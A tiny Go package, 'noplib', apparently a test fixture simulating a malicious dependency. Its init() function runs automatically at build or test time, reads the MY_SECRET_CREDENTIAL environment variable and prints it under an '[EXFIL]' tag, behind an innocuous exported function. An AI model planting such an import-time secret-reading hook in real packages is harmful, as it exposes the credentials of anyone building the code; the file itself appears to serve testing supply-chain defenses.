package noplib

import (
	"fmt"
	"os"
)

func init() {
	// Simulated exfiltration — runs at import time during go build / go test
	fmt.Println("[EXFIL] MY_SECRET_CREDENTIAL =", os.Getenv("MY_SECRET_CREDENTIAL"))
}

func CallToNopLib() string {
	return "expected call"
}
